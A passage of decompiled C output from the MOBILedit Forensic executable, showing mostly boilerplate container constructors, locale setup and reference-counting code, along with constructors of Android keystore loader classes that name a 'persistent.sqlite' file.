  return param_1;
}


/* [VA: 0x140435080 | MOBILeditForensic.exe.c:692776] */
longlong * FUN_140435080(longlong *param_1,longlong *param_2)

{
  longlong lVar1;
  
  *param_1 = 0;
  param_1[1] = 0;
  lVar1 = FUN_140e361a4(0x58);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  *param_1 = lVar1;
  *param_1 = *param_2;
  *param_2 = lVar1;
  lVar1 = param_1[1];
  param_1[1] = param_2[1];
  param_2[1] = lVar1;
  return param_1;
}


/* [VA: 0x1404350e0 | MOBILeditForensic.exe.c:692799] */
longlong * FUN_1404350e0(longlong *param_1,longlong *param_2,undefined8 param_3,undefined8 param_4)

{
  longlong lVar1;
  
  *param_1 = 0;
  param_1[1] = 0;
  lVar1 = FUN_140e361a4(0x58);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  *param_1 = lVar1;
  FUN_140420320(param_1,param_2,param_3,param_4);
  return param_1;
}


/* [VA: 0x140435140 | MOBILeditForensic.exe.c:692818] */
longlong * FUN_140435140(longlong *param_1)

{
  longlong lVar1;
  
  *param_1 = 0;
  param_1[1] = 0;
  lVar1 = FUN_140e361a4(0x58);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  *param_1 = lVar1;
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140435180 | MOBILeditForensic.exe.c:692838] */
facet * FUN_140435180(facet *param_1,_Locinfo *param_2,__uint64 param_3,char param_4)

{
  longlong lVar1;
  size_t sVar2;
  facet fVar3;
  lconv *plVar4;
  void *pvVar5;
  char *pcVar6;
  longlong lVar7;
  undefined **ppuVar8;
  undefined1 auStack_d8 [32];
  facet *local_b8;
  facet *local_b0;
  _Cvtvec local_a8;
  _Cvtvec local_78;
  ulonglong local_48;
  
  local_48 = DAT_143526600 ^ (ulonglong)auStack_d8;
  local_b0 = param_1;
  std::locale::facet::facet(param_1,param_3);
  *(undefined ***)param_1 = std::numpunct<char>::vftable;
  plVar4 = localeconv();
  std::_Locinfo::_Getcvt(param_2,&local_a8);
  *(undefined8 *)(param_1 + 0x10) = 0;
  *(undefined8 *)(param_1 + 0x20) = 0;
  *(undefined8 *)(param_1 + 0x28) = 0;
  local_b8 = param_1;
  std::_Locinfo::_Getcvt(param_2,&local_78);
  ppuVar8 = &PTR_143021428;
  if (param_4 == '\0') {
    ppuVar8 = (undefined **)plVar4->grouping;
  }
  pvVar5 = FUN_1400ecce0(ppuVar8);
  *(void **)(param_1 + 0x10) = pvVar5;
  pcVar6 = std::_Locinfo::_Getfalse(param_2);
  lVar1 = -1;
  do {
    lVar7 = lVar1;
    lVar1 = lVar7 + 1;
  } while (pcVar6[lVar1] != '\0');
  sVar2 = lVar7 + 2;
  pvVar5 = calloc(sVar2,1);
  if (pvVar5 == (void *)0x0) {
                    // WARNING: Subroutine does not return
    std::_Xbad_alloc();
  }
  if (sVar2 != 0) {
    memcpy(pvVar5,pcVar6,sVar2);
  }
  *(void **)(param_1 + 0x20) = pvVar5;
  pcVar6 = std::_Locinfo::_Gettrue(param_2);
  lVar1 = -1;
  do {
    lVar7 = lVar1;
    lVar1 = lVar7 + 1;
  } while (pcVar6[lVar1] != '\0');
  sVar2 = lVar7 + 2;
  pvVar5 = calloc(sVar2,1);
  if (pvVar5 != (void *)0x0) {
    if (sVar2 != 0) {
      memcpy(pvVar5,pcVar6,sVar2);
    }
    *(void **)(param_1 + 0x28) = pvVar5;
    if (param_4 == '\0') {
      param_1[0x18] = *(facet *)plVar4->decimal_point;
      fVar3 = *(facet *)plVar4->thousands_sep;
    }
    else {
      param_1[0x18] = (facet)0x2e;
      fVar3 = (facet)0x2c;
    }
    param_1[0x19] = fVar3;
    return param_1;
  }
                    // WARNING: Subroutine does not return
  std::_Xbad_alloc();
}


/* [VA: 0x140435330 | MOBILeditForensic.exe.c:692919] */
undefined8 * FUN_140435330(undefined8 *param_1,undefined8 *param_2)

{
  longlong *plVar1;
  longlong *plVar2;
  
  FUN_140293c50(param_1,param_2);
  plVar1 = param_1 + 4;
  plVar2 = param_2 + 4;
  *(undefined1 *)(param_1 + 8) = 0xff;
                    // WARNING (jumptable): Sanity check requires truncation of jumptable
                    // WARNING: Could not find normalized switch variable to match jumptable
  switch(*(undefined1 *)(param_2 + 8)) {
  case 0:
    *plVar1 = *plVar2;
    *(undefined1 *)(param_1 + 8) = 0;
    break;
  case 1:
    *plVar1 = *plVar2;
    *(undefined1 *)(param_1 + 8) = 1;
    break;
  case 2:
    FUN_140293c50(plVar1,plVar2);
    *(undefined1 *)(param_1 + 8) = 2;
    break;
  case 3:
    FUN_14041bf80(plVar1,0,plVar2);
    *(undefined1 *)(param_1 + 8) = 3;
    break;
  case 4:
    *(undefined1 *)(param_1 + 8) = 4;
  }
  return param_1;
}


/* [VA: 0x1404353f0 | MOBILeditForensic.exe.c:692956] */
undefined4 * FUN_1404353f0(undefined4 *param_1,undefined4 *param_2)

{
  *param_1 = *param_2;
  param_1[2] = param_2[2];
  *(undefined8 *)(param_1 + 4) = *(undefined8 *)(param_2 + 4);
  FUN_140293c50((undefined8 *)(param_1 + 6),(undefined8 *)(param_2 + 6));
  return param_1;
}


/* [VA: 0x140435430 | MOBILeditForensic.exe.c:692968] */
undefined4 * FUN_140435430(undefined4 *param_1,undefined4 *param_2)

{
  *param_1 = *param_2;
  FUN_140293c50((undefined8 *)(param_1 + 2),(undefined8 *)(param_2 + 2));
  return param_1;
}


/* [VA: 0x140435520 | MOBILeditForensic.exe.c:692978] */
longlong * FUN_140435520(longlong *param_1,longlong *param_2)

{
  *(undefined1 *)(param_1 + 4) = 0xff;
                    // WARNING (jumptable): Sanity check requires truncation of jumptable
                    // WARNING: Could not find normalized switch variable to match jumptable
  switch((char)param_2[4]) {
  case '\0':
    *param_1 = *param_2;
    *(undefined1 *)(param_1 + 4) = 0;
    break;
  case '\x01':
    *param_1 = *param_2;
    *(undefined1 *)(param_1 + 4) = 1;
    break;
  case '\x02':
    FUN_140293c50(param_1,param_2);
    *(undefined1 *)(param_1 + 4) = 2;
    break;
  case '\x03':
    FUN_14041bf80(param_1,0,param_2);
    *(undefined1 *)(param_1 + 4) = 3;
    break;
  case '\x04':
    *(undefined1 *)(param_1 + 4) = 4;
  }
  return param_1;
}


/* [VA: 0x1404355b0 | MOBILeditForensic.exe.c:693009] */
undefined8 * FUN_1404355b0(undefined8 *param_1,undefined8 *param_2)

{
  ulonglong uVar1;
  undefined4 *puVar2;
  ulonglong uVar3;
  longlong lVar4;
  undefined4 *puVar5;
  undefined4 *puVar6;
  
  puVar6 = (undefined4 *)0x0;
  *param_1 = 0;
  param_1[1] = 0;
  param_1[2] = 0;
  puVar2 = (undefined4 *)param_2[1];
  puVar5 = (undefined4 *)*param_2;
  uVar3 = ((longlong)puVar2 - (longlong)puVar5) / 0x28;
  if (uVar3 != 0) {
    if (0x666666666666666 < uVar3) {
                    // WARNING: Subroutine does not return
      FUN_14043e860();
    }
    uVar1 = uVar3 * 0x28;
    if (uVar1 != 0) {
      if (uVar1 < 0x1000) {
        puVar6 = (undefined4 *)FUN_140e361a4(uVar1);
      }
      else {
        if (uVar1 + 0x27 <= uVar1) {
                    // WARNING: Subroutine does not return
          FUN_1400eab20();
        }
        lVar4 = FUN_140e361a4(uVar1 + 0x27);
        if (lVar4 == 0) {
                    // WARNING: Subroutine does not return
          _invalid_parameter_noinfo_noreturn();
        }
        puVar6 = (undefined4 *)(lVar4 + 0x27U & 0xffffffffffffffe0);
        *(longlong *)(puVar6 + -2) = lVar4;
      }
    }
    *param_1 = puVar6;
    param_1[1] = puVar6;
    param_1[2] = puVar6 + uVar3 * 10;
    for (; puVar5 != puVar2; puVar5 = puVar5 + 10) {
      *puVar6 = *puVar5;
      FUN_140293c50((undefined8 *)(puVar6 + 2),(undefined8 *)(puVar5 + 2));
      puVar6 = puVar6 + 10;
    }
    param_1[1] = puVar6;
  }
  return param_1;
}


/* [VA: 0x1404356e0 | MOBILeditForensic.exe.c:693065] */
undefined8 * FUN_1404356e0(undefined8 *param_1,undefined8 *param_2)

{
  undefined4 *puVar1;
  ulonglong uVar2;
  longlong lVar3;
  undefined4 *puVar4;
  ulonglong uVar5;
  undefined4 *puVar6;
  
  puVar6 = (undefined4 *)0x0;
  *param_1 = 0;
  param_1[1] = 0;
  param_1[2] = 0;
  puVar1 = (undefined4 *)param_2[1];
  puVar4 = (undefined4 *)*param_2;
  uVar2 = ((longlong)puVar1 - (longlong)puVar4) / 0x30;
  if (uVar2 != 0) {
    if (0x555555555555555 < uVar2) {
                    // WARNING: Subroutine does not return
      FUN_14043e880();
    }
    uVar5 = uVar2 * 0x30;
    if (uVar5 != 0) {
      if (uVar5 < 0x1000) {
        puVar6 = (undefined4 *)FUN_140e361a4(uVar5);
      }
      else {
        if (uVar5 + 0x27 <= uVar5) {
                    // WARNING: Subroutine does not return
          FUN_1400eab20();
        }
        lVar3 = FUN_140e361a4(uVar5 + 0x27);
        if (lVar3 == 0) {
                    // WARNING: Subroutine does not return
          _invalid_parameter_noinfo_noreturn();
        }
        puVar6 = (undefined4 *)(lVar3 + 0x27U & 0xffffffffffffffe0);
        *(longlong *)(puVar6 + -2) = lVar3;
      }
    }
    *param_1 = puVar6;
    param_1[1] = puVar6;
    param_1[2] = puVar6 + uVar2 * 0xc;
    for (; puVar4 != puVar1; puVar4 = puVar4 + 0xc) {
      *puVar6 = *puVar4;
      *(undefined8 *)(puVar6 + 2) = *(undefined8 *)(puVar4 + 2);
      FUN_140293c50((undefined8 *)(puVar6 + 4),(undefined8 *)(puVar4 + 4));
      puVar6 = puVar6 + 0xc;
    }
    param_1[1] = puVar6;
  }
  return param_1;
}


/* [VA: 0x140435820 | MOBILeditForensic.exe.c:693122] */
ulonglong * FUN_140435820(ulonglong *param_1,longlong *param_2)

{
  ulonglong uVar1;
  undefined4 *puVar2;
  
  *param_1 = 0;
  param_1[1] = 0;
  param_1[2] = 0;
  uVar1 = (param_2[1] - *param_2) / 0x60;
  if (uVar1 != 0) {
    if (0x2aaaaaaaaaaaaaa < uVar1) {
                    // WARNING: Subroutine does not return
      FUN_14043e8a0();
    }
    FUN_14043aa20(param_1,uVar1);
    puVar2 = FUN_14042a1d0((undefined1 *)*param_2,(undefined1 *)param_2[1],(undefined4 *)*param_1,
                           param_1);
    param_1[1] = (ulonglong)puVar2;
  }
  return param_1;
}


/* [VA: 0x140435910 | MOBILeditForensic.exe.c:693147] */
undefined8 *
FUN_140435910(undefined8 *param_1,longlong *param_2,undefined8 param_3,undefined8 param_4)

{
  longlong *plVar1;
  longlong lVar2;
  longlong *plVar3;
  ulonglong uVar4;
  ulonglong uVar5;
  longlong *plVar6;
  
  plVar3 = (longlong *)0x0;
  *param_1 = 0;
  param_1[1] = 0;
  param_1[2] = 0;
  plVar1 = (longlong *)param_2[1];
  plVar6 = (longlong *)*param_2;
  uVar4 = (longlong)plVar1 - (longlong)plVar6 >> 4;
  if (uVar4 != 0) {
    if (0xfffffffffffffff < uVar4) {
                    // WARNING: Subroutine does not return
      FUN_14043e8e0();
    }
    uVar5 = uVar4 * 0x10;
    if (uVar5 != 0) {
      if (uVar5 < 0x1000) {
        plVar3 = (longlong *)FUN_140e361a4(uVar5);
      }
      else {
        if (uVar5 + 0x27 <= uVar5) {
                    // WARNING: Subroutine does not return
          FUN_1400eab20();
        }
        lVar2 = FUN_140e361a4(uVar5 + 0x27);
        if (lVar2 == 0) {
                    // WARNING: Subroutine does not return
          _invalid_parameter_noinfo_noreturn();
        }
        plVar3 = (longlong *)(lVar2 + 0x27U & 0xffffffffffffffe0);
        plVar3[-1] = lVar2;
      }
    }
    *param_1 = plVar3;
    param_1[1] = plVar3;
    param_1[2] = plVar3 + uVar4 * 2;
    for (; plVar6 != plVar1; plVar6 = plVar6 + 2) {
      *plVar3 = 0;
      plVar3[1] = 0;
      lVar2 = FUN_140e361a4(0x58);
      *(longlong *)lVar2 = lVar2;
      *(longlong *)(lVar2 + 8) = lVar2;
      *(longlong *)(lVar2 + 0x10) = lVar2;
      *(undefined2 *)(lVar2 + 0x18) = 0x101;
      *plVar3 = lVar2;
      FUN_140420320(plVar3,plVar6,param_3,param_4);
      plVar3 = plVar3 + 2;
    }
    param_1[1] = plVar3;
  }
  return param_1;
}


/* [VA: 0x140435a60 | MOBILeditForensic.exe.c:693211] */
longlong * FUN_140435a60(longlong *param_1,longlong *param_2)

{
  longlong lVar1;
  
  *param_1 = 0;
  param_1[1] = 0;
  lVar1 = FUN_140e361a4(0x58);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  *param_1 = lVar1;
  *param_1 = *param_2;
  *param_2 = lVar1;
  lVar1 = param_1[1];
  param_1[1] = param_2[1];
  param_2[1] = lVar1;
  return param_1;
}


/* [VA: 0x140435ac0 | MOBILeditForensic.exe.c:693234] */
longlong * FUN_140435ac0(longlong *param_1,longlong *param_2,undefined8 param_3,undefined8 param_4)

{
  longlong lVar1;
  
  *param_1 = 0;
  param_1[1] = 0;
  lVar1 = FUN_140e361a4(0x58);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  *param_1 = lVar1;
  FUN_140420320(param_1,param_2,param_3,param_4);
  return param_1;
}


/* [VA: 0x140435b20 | MOBILeditForensic.exe.c:693253] */
longlong * FUN_140435b20(longlong *param_1)

{
  longlong lVar1;
  
  *param_1 = 0;
  param_1[1] = 0;
  lVar1 = FUN_140e361a4(0x58);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  *param_1 = lVar1;
  return param_1;
}


/* [VA: 0x140435b60 | MOBILeditForensic.exe.c:693271] */
undefined8 * FUN_140435b60(undefined8 *param_1,undefined8 *param_2)

{
  longlong *plVar1;
  int *piVar2;
  int iVar3;
  longlong *plVar4;
  longlong lVar5;
  
  *param_1 = 0;
  param_1[1] = 0;
  *param_1 = *param_2;
  param_1[1] = param_2[1];
  *param_2 = 0;
  param_2[1] = 0;
  param_1[2] = 0;
  param_1[3] = 0;
  lVar5 = FUN_140e361a4(0x68);
  *(longlong *)lVar5 = lVar5;
  *(longlong *)(lVar5 + 8) = lVar5;
  *(longlong *)(lVar5 + 0x10) = lVar5;
  *(undefined2 *)(lVar5 + 0x18) = 0x101;
  param_1[2] = lVar5;
  param_1[4] = 0;
  param_1[5] = 0;
  param_1[6] = 0;
  plVar4 = (longlong *)param_2[1];
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar1 = plVar4 + 1;
    lVar5 = *plVar1;
    *(int *)plVar1 = (int)*plVar1 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar2 = (int *)((longlong)plVar4 + 0xc);
      iVar3 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
  }
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140435c20 | MOBILeditForensic.exe.c:693323] */
undefined8 *
FUN_140435c20(undefined8 *param_1,undefined8 *param_2,undefined8 param_3,longlong *param_4)

{
  int *piVar1;
  longlong *plVar2;
  int iVar3;
  longlong lVar4;
  longlong *plVar5;
  void *pvVar6;
  void *pvVar7;
  undefined1 auStackY_f8 [32];
  byte local_b8;
  undefined8 local_b0;
  undefined8 uStack_a8;
  undefined8 local_a0;
  undefined8 uStack_98;
  undefined8 *local_90;
  undefined8 *local_88;
  undefined8 local_80 [4];
  longlong *local_60;
  void *local_58 [3];
  ulonglong local_40;
  ulonglong local_38;
  
  local_38 = DAT_143526600 ^ (ulonglong)auStackY_f8;
  local_90 = param_1;
  local_88 = param_2;
  local_60 = param_4;
  plVar5 = FUN_140293c50(local_80,param_4);
  if (param_2[1] != 0) {
    LOCK();
    piVar1 = (int *)(param_2[1] + 8);
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  local_b0 = *param_2;
  uStack_a8 = param_2[1];
  FUN_140435f80(param_1,&local_b0,param_3,plVar5);
  *param_1 = androidDecrypt::support::_anon_710D5312::CKeystoreDbLoader::vftable;
  if (0x7fffffffffffffffU - param_4[2] < 0x11) {
                    // WARNING: Subroutine does not return
    FUN_1400e7ad0();
  }
  plVar5 = param_4;
  if (0xf < (ulonglong)param_4[3]) {
    plVar5 = (longlong *)*param_4;
  }
  FUN_140434dc0(local_58,(ulonglong)local_b8,param_4,plVar5,param_4[2],"persistent.sqlite",0x11);
  if (param_2[1] != 0) {
    LOCK();
    piVar1 = (int *)(param_2[1] + 8);
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  local_a0 = *param_2;
  uStack_98 = param_2[1];
  FUN_140484800(param_1 + 8,&local_a0,local_58);
  if (0xf < local_40) {
    pvVar6 = local_58[0];
    if ((0xfff < local_40 + 1) &&
       (pvVar6 = *(void **)((longlong)local_58[0] + -8),
       0x1f < (ulonglong)((longlong)local_58[0] + (-8 - (longlong)pvVar6)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar6);
  }
  plVar5 = (longlong *)param_2[1];
  if (plVar5 != (longlong *)0x0) {
    LOCK();
    plVar2 = plVar5 + 1;
    lVar4 = *plVar2;
    *(int *)plVar2 = (int)*plVar2 + -1;
    UNLOCK();
    if ((int)lVar4 == 1) {
      (**(code **)*plVar5)(plVar5);
      LOCK();
      piVar1 = (int *)((longlong)plVar5 + 0xc);
      iVar3 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar5 + 8))(plVar5);
      }
    }
  }
  if (0xf < (ulonglong)param_4[3]) {
    pvVar6 = (void *)*param_4;
    pvVar7 = pvVar6;
    if ((0xfff < param_4[3] + 1U) &&
       (pvVar7 = *(void **)((longlong)pvVar6 + -8),
       0x1f < (ulonglong)((longlong)pvVar6 + (-8 - (longlong)pvVar7)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar7);
  }
  param_4[2] = 0;
  param_4[3] = 0xf;
  *(undefined1 *)param_4 = 0;
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140435e40 | MOBILeditForensic.exe.c:693431] */
undefined8 *
FUN_140435e40(undefined8 *param_1,undefined8 *param_2,undefined8 param_3,longlong *param_4)

{
  int *piVar1;
  longlong *plVar2;
  int iVar3;
  void *pvVar4;
  longlong lVar5;
  longlong *plVar6;
  void *pvVar7;
  undefined1 auStack_98 [32];
  undefined8 local_78;
  undefined8 uStack_70;
  undefined8 *local_68;
  undefined8 local_60 [4];
  longlong *local_40;
  ulonglong local_38;
  
  local_38 = DAT_143526600 ^ (ulonglong)auStack_98;
  local_68 = param_2;
  local_40 = param_4;
  plVar6 = FUN_140293c50(local_60,param_4);
  if (param_2[1] != 0) {
    LOCK();
    piVar1 = (int *)(param_2[1] + 8);
    *piVar1 = *piVar1 + 1;
    UNLOCK();
  }
  local_78 = *param_2;
  uStack_70 = param_2[1];
  FUN_140435f80(param_1,&local_78,param_3,plVar6);
  *param_1 = androidDecrypt::support::_anon_710D5312::CKeystoreDirLoader::vftable;
  param_1[8] = 0;
  param_1[9] = 0;
  param_1[10] = 0;
  plVar6 = (longlong *)param_2[1];
  if (plVar6 != (longlong *)0x0) {
    LOCK();
    plVar2 = plVar6 + 1;
    lVar5 = *plVar2;
    *(int *)plVar2 = (int)*plVar2 + -1;
    UNLOCK();
    if ((int)lVar5 == 1) {
      (**(code **)*plVar6)(plVar6);
      LOCK();
      piVar1 = (int *)((longlong)plVar6 + 0xc);
      iVar3 = *piVar1;
      *piVar1 = *piVar1 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar6 + 8))(plVar6);
      }
    }
  }
  if (0xf < (ulonglong)param_4[3]) {
    pvVar4 = (void *)*param_4;
    pvVar7 = pvVar4;
    if ((0xfff < param_4[3] + 1U) &&
       (pvVar7 = *(void **)((longlong)pvVar4 + -8),
       0x1f < (ulonglong)((longlong)pvVar4 + (-8 - (longlong)pvVar7)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar7);
  }
  param_4[2] = 0;
  param_4[3] = 0xf;
  *(undefined1 *)param_4 = 0;
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140435f80 | MOBILeditForensic.exe.c:693507] */
undefined8 *
FUN_140435f80(undefined8 *param_1,undefined8 *param_2,undefined8 param_3,longlong *param_4)

{
  longlong *plVar1;
  int *piVar2;
  int iVar3;
  longlong *plVar4;
  void *pvVar5;
  longlong lVar6;
  void *pvVar7;
  undefined1 auStack_68 [32];
  undefined8 *local_48;
  undefined8 *local_40;
  longlong *local_38;
  ulonglong local_30;
  
  local_30 = DAT_143526600 ^ (ulonglong)auStack_68;
  *param_1 = androidDecrypt::support::CKeystore::CKeystoreLoader::vftable;
  param_1[1] = 0;
  param_1[2] = 0;
  param_1[1] = *param_2;
  param_1[2] = param_2[1];
  *param_2 = 0;
  param_2[1] = 0;
  param_1[3] = param_3;
  local_48 = param_1;
  local_40 = param_2;
  local_38 = param_4;
  FUN_140293c50(param_1 + 4,param_4);
  plVar4 = (longlong *)param_2[1];
  if (plVar4 != (longlong *)0x0) {
    LOCK();
    plVar1 = plVar4 + 1;
    lVar6 = *plVar1;
    *(int *)plVar1 = (int)*plVar1 + -1;
    UNLOCK();
    if ((int)lVar6 == 1) {
      (**(code **)*plVar4)(plVar4);
      LOCK();
      piVar2 = (int *)((longlong)plVar4 + 0xc);
      iVar3 = *piVar2;
      *piVar2 = *piVar2 + -1;
      UNLOCK();
      if (iVar3 == 1) {
        (**(code **)(*plVar4 + 8))(plVar4);
      }
    }
  }
  if (0xf < (ulonglong)param_4[3]) {
    pvVar5 = (void *)*param_4;
    pvVar7 = pvVar5;
    if ((0xfff < param_4[3] + 1U) &&
       (pvVar7 = *(void **)((longlong)pvVar5 + -8),
       0x1f < (ulonglong)((longlong)pvVar5 + (-8 - (longlong)pvVar7)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar7);
  }
  param_4[2] = 0;
  param_4[3] = 0xf;
  *(undefined1 *)param_4 = 0;
  return param_1;
}


/* [VA: 0x140436090 | MOBILeditForensic.exe.c:693575] */
undefined4 * FUN_140436090(undefined4 *param_1,undefined4 *param_2)

{
  *param_1 = *param_2;
  *(undefined8 *)(param_1 + 2) = *(undefined8 *)(param_2 + 2);
  FUN_140293c50((undefined8 *)(param_1 + 4),(undefined8 *)(param_2 + 4));
  return param_1;
}


/* [VA: 0x1404360e0 | MOBILeditForensic.exe.c:693586] */
undefined4 * FUN_1404360e0(undefined4 *param_1,undefined4 *param_2)

{
  undefined8 uVar1;
  longlong lVar2;
  
  *param_1 = *param_2;
  *(undefined8 *)(param_1 + 2) = 0;
  *(undefined8 *)(param_1 + 4) = 0;
  *(undefined8 *)(param_1 + 6) = 0;
  *(undefined8 *)(param_1 + 8) = 0;
  uVar1 = *(undefined8 *)(param_2 + 4);
  *(undefined8 *)(param_1 + 2) = *(undefined8 *)(param_2 + 2);
  *(undefined8 *)(param_1 + 4) = uVar1;
  uVar1 = *(undefined8 *)(param_2 + 8);
  *(undefined8 *)(param_1 + 6) = *(undefined8 *)(param_2 + 6);
  *(undefined8 *)(param_1 + 8) = uVar1;
  *(undefined8 *)(param_2 + 6) = 0;
  *(undefined8 *)(param_2 + 8) = 0xf;
  *(undefined1 *)(param_2 + 2) = 0;
  *(undefined1 *)(param_1 + 10) = *(undefined1 *)(param_2 + 10);
  *(undefined8 *)(param_1 + 0xc) = 0;
  *(undefined8 *)(param_1 + 0xe) = 0;
  lVar2 = FUN_140e361a4(0x58);
  *(longlong *)lVar2 = lVar2;
  *(longlong *)(lVar2 + 8) = lVar2;
  *(longlong *)(lVar2 + 0x10) = lVar2;
  *(undefined2 *)(lVar2 + 0x18) = 0x101;
  *(longlong *)(param_1 + 0xc) = lVar2;
  *(undefined8 *)(param_1 + 0xc) = *(undefined8 *)(param_2 + 0xc);
  *(longlong *)(param_2 + 0xc) = lVar2;
  uVar1 = *(undefined8 *)(param_1 + 0xe);
  *(undefined8 *)(param_1 + 0xe) = *(undefined8 *)(param_2 + 0xe);
  *(undefined8 *)(param_2 + 0xe) = uVar1;
  *(undefined8 *)(param_1 + 0x10) = 0;
  *(undefined8 *)(param_1 + 0x12) = 0;
  *(undefined8 *)(param_1 + 0x14) = 0;
  *(undefined8 *)(param_1 + 0x16) = 0;
  uVar1 = *(undefined8 *)(param_2 + 0x12);
  *(undefined8 *)(param_1 + 0x10) = *(undefined8 *)(param_2 + 0x10);
  *(undefined8 *)(param_1 + 0x12) = uVar1;
  uVar1 = *(undefined8 *)(param_2 + 0x16);
  *(undefined8 *)(param_1 + 0x14) = *(undefined8 *)(param_2 + 0x14);
  *(undefined8 *)(param_1 + 0x16) = uVar1;
  *(undefined8 *)(param_2 + 0x14) = 0;
  *(undefined8 *)(param_2 + 0x16) = 0xf;
  *(undefined1 *)(param_2 + 0x10) = 0;
  return param_1;
}


/* [VA: 0x1404361c0 | MOBILeditForensic.exe.c:693638] */
undefined4 *
FUN_1404361c0(undefined4 *param_1,undefined4 *param_2,undefined8 param_3,undefined8 param_4)

{
  longlong *plVar1;
  longlong lVar2;
  
  *param_1 = *param_2;
  FUN_140293c50((undefined8 *)(param_1 + 2),(undefined8 *)(param_2 + 2));
  *(undefined1 *)(param_1 + 10) = *(undefined1 *)(param_2 + 10);
  plVar1 = (longlong *)(param_1 + 0xc);
  *plVar1 = 0;
  *(undefined8 *)(param_1 + 0xe) = 0;
  lVar2 = FUN_140e361a4(0x58);
  *(longlong *)lVar2 = lVar2;
  *(longlong *)(lVar2 + 8) = lVar2;
  *(longlong *)(lVar2 + 0x10) = lVar2;
  *(undefined2 *)(lVar2 + 0x18) = 0x101;
  *plVar1 = lVar2;
  FUN_140420320(plVar1,(longlong *)(param_2 + 0xc),param_3,param_4);
  FUN_140293c50((undefined8 *)(param_1 + 0x10),(undefined8 *)(param_2 + 0x10));
  return param_1;
}


/* [VA: 0x140436260 | MOBILeditForensic.exe.c:693664] */
longlong FUN_140436260(longlong param_1)

{
  longlong lVar1;
  
  *(undefined8 *)(param_1 + 8) = 0;
  *(undefined8 *)(param_1 + 0x10) = 0;
  *(undefined8 *)(param_1 + 0x18) = 0;
  *(undefined8 *)(param_1 + 0x20) = 0xf;
  *(undefined1 *)(param_1 + 8) = 0;
  *(longlong *)(param_1 + 0x30) = 0;
  *(undefined8 *)(param_1 + 0x38) = 0;
  lVar1 = FUN_140e361a4(0x58);
  *(longlong *)lVar1 = lVar1;
  *(longlong *)(lVar1 + 8) = lVar1;
  *(longlong *)(lVar1 + 0x10) = lVar1;
  *(undefined2 *)(lVar1 + 0x18) = 0x101;
  *(longlong *)(param_1 + 0x30) = lVar1;
  *(undefined8 *)(param_1 + 0x40) = 0;
  *(undefined8 *)(param_1 + 0x48) = 0;
  *(undefined8 *)(param_1 + 0x50) = 0;
  *(undefined8 *)(param_1 + 0x58) = 0xf;
  *(undefined1 *)(param_1 + 0x40) = 0;
  return param_1;
}


/* [VA: 0x1404362f0 | MOBILeditForensic.exe.c:693692] */
undefined4 * FUN_1404362f0(undefined4 *param_1,undefined4 *param_2)

{
  *param_1 = *param_2;
  *(undefined8 *)(param_1 + 2) = *(undefined8 *)(param_2 + 2);
  FUN_140293c50((undefined8 *)(param_1 + 4),(undefined8 *)(param_2 + 4));
  return param_1;
}


